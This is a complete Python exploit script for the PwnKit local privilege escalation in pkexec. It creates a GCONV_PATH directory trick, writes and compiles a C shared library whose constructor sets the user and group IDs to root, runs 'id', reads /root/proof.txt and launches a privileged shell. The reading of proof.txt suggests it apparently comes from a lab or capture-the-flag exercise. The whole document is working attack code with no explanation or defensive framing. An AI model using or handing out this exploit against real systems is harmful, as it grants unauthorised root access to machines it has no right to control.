import os

os.chdir("/tmp")
os.makedirs("GCONV_PATH=.", exist_ok=True)
open("GCONV_PATH=./lol", "w").close()

with open("lol", "w") as f:
    f.write("module UTF-8// PWNKIT// pwnkit 2\n")

with open("pwnkit.c", "w") as f:
    f.write("#include <stdio.h>\n")
    f.write("#include <stdlib.h>\n")
    f.write("#include <unistd.h>\n")
    f.write("void gconv() __attribute__((constructor));\n")
    f.write("void gconv(){\n")
    f.write("  setuid(0);setgid(0);\n")
    f.write("  system(\"id\");\n")
    f.write("  system(\"cat /root/proof.txt\");\n")
    f.write("  system(\"/bin/bash -p\");\n")
    f.write("}\n")

os.system("gcc pwnkit.c -o pwnkit.so -shared -fPIC")
os.environ["CHARSET_DIR"] = "."
os.environ["GCONV_PATH"] = "."
os.system("pkexec --help")
